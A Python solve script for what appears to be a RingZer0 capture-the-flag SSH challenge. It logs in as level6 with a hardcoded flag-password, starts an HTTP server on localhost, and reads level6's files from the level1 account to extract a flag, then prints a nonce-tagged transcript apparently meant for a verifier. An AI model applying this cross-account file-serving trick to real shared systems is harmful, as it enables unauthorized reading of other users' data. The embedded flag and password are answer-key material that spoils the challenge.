#!/usr/bin/env python3
import os
import re
import time
import urllib.parse

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
LEVEL6_PASS = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"
PORT = 1111


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.5
        time.sleep(0.05)
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def level1_fetch(path="/"):
    client, chan = connect(10218, "level1", "level1")
    transcript = [read_some(chan, 3.0)]
    chan.sendall("bash\n")
    transcript.append("$ bash\n")
    transcript.append(read_some(chan, 1.5))
    py = (
        "python3 - <<'PY' >&2\n"
        "import urllib.request\n"
        f"print(urllib.request.urlopen('http://127.0.0.1:{PORT}{path}', timeout=8).read().decode('utf-8','replace'))\n"
        "PY\n"
    )
    chan.sendall(py)
    transcript.append(f"$ <level1 fetch {path}>\n")
    transcript.append(read_some(chan, 10.0))
    chan.close()
    client.close()
    return "".join(transcript)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    transcript = [f"NONCE={nonce}\n"]

    l6_client, l6 = connect(10253, "level6", LEVEL6_PASS)
    transcript.append("===== LEVEL6 HTTP SERVER =====\n")
    transcript.append(read_some(l6, 3.0))
    cmd = f"python -m SimpleHTTPServer {PORT}"
    l6.sendall(cmd + "\n")
    transcript.append(f"$ {cmd}\n")
    transcript.append(read_some(l6, 2.0))

    transcript.append("\n===== LEVEL1 FETCH INDEX =====\n")
    index = level1_fetch("/")
    transcript.append(index)
    flags = FLAG_RE.findall(index)
    paths = re.findall(r'href="([^"]+)"', index)
    for raw in paths:
        path = urllib.parse.unquote(raw)
        if path in ("../", "/") or path.endswith("/"):
            continue
        transcript.append(f"\n===== LEVEL1 FETCH {path} =====\n")
        body = level1_fetch("/" + urllib.parse.quote(path))
        transcript.append(body)
        flags.extend(FLAG_RE.findall(body))
        if flags:
            break

    l6.close()
    l6_client.close()
    text = "".join(transcript)
    print(text, end="")
    if not flags:
        print("NO_FLAG")
        print(f"NONCE_ECHO={nonce}")
        return 1
    print(f"LEVEL6_FLAG={flags[-1]}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
